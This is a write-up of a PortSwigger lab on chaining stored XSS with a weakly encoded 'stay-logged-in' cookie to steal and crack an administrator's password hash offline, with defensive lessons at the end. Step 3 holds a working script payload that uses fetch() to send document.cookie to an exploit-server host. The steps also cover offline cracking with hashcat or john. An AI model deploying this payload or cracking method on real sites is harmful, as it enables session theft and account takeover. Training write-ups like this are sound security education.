# Lab: Offline Password Cracking

**Category:** Authentication (Other Mechanisms)
**Difficulty:** Expert
**Lab link:** https://portswigger.net/web-security/authentication/other-mechanisms/lab-offline-password-cracking

## Overview

This lab combines a stored Cross-Site Scripting (XSS) vulnerability with
a weakly-designed "stay logged in" cookie. The cookie encodes the
username and a hash of the password using weak encoding, rather than an
opaque, unguessable session token. The goal is to use the XSS bug to
steal the administrator's "stay logged in" cookie, decode and crack the
password hash offline, and log in as `administrator`.

## Vulnerability Point Identified

- **Cookie:** `stay-logged-in` — its value is a weakly-encoded
  combination of username and password hash (e.g.
  `base64(username:md5(password))`).
- **Secondary vector:** A stored XSS vulnerability somewhere on the site
  (e.g. in a blog comment field) that an administrator user will
  eventually view.

## Analysis / Steps to Reproduce

1. Log in as a low-privilege user with "Stay logged in" checked, and
   inspect the resulting `stay-logged-in` cookie value.

![alt text](screenshots/4.1.png)

2. Base64-decode the cookie value and observe it reveals a structure like
   `username:password_hash`, confirming the weak encoding scheme.

![alt text](screenshots/4.2.png)

3. Locate the stored XSS vulnerability (e.g. a blog comment form that
   doesn't sanitize its `comment` field) and craft a payload that
   exfiltrates `document.cookie` to an attacker-controlled endpoint (the
   lab's exploit server):
   
   <script>
     fetch('https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/log?c=' + encodeURIComponent(document.cookie));
   </script>

4. Wait for (or trigger) the administrator to view the page containing
   your payload (the lab simulates this automatically once the stored
   XSS is in place).

5. Check the exploit server's access log for the exfiltrated
   `stay-logged-in` cookie value belonging to the administrator.

![alt text](screenshots/4.3.png)

6. Base64-decode the captured cookie to recover
   `administrator:<password_hash>`.

7. Crack the hash offline using a wordlist and a hash-cracking tool (e.g.
   `hashcat` or `john`), trying the provided/common candidate password
   list against the hash algorithm identified:

![alt text](screenshots/4.4.png)

8. Log in as `administrator` using the recovered plaintext password.

## Result

The lab is solved once you successfully log in as `administrator` using
the offline-cracked password. PortSwigger marks the lab as **Solved**.

![alt text](screenshots/4.5.png)

## Key Concepts

- **Persistent-login tokens must be opaque and unguessable:** Encoding
  the username and a password hash directly into a cookie — rather than
  using a random, server-validated, revocable token — turns any leak of
  that cookie into a direct password-cracking opportunity.
- **Vulnerability chaining:** Neither the weak cookie design nor the
  stored XSS alone fully compromises the admin account — it's the
  combination (XSS to exfiltrate the cookie, weak encoding to expose the
  hash) that enables full offline cracking.
- **Fast hash algorithms (like bare MD5) are crackable at scale:**
  Without a slow, salted hashing algorithm (bcrypt, scrypt, Argon2), even
  a moderately complex password can be recovered quickly with commodity
  hardware and a good wordlist.
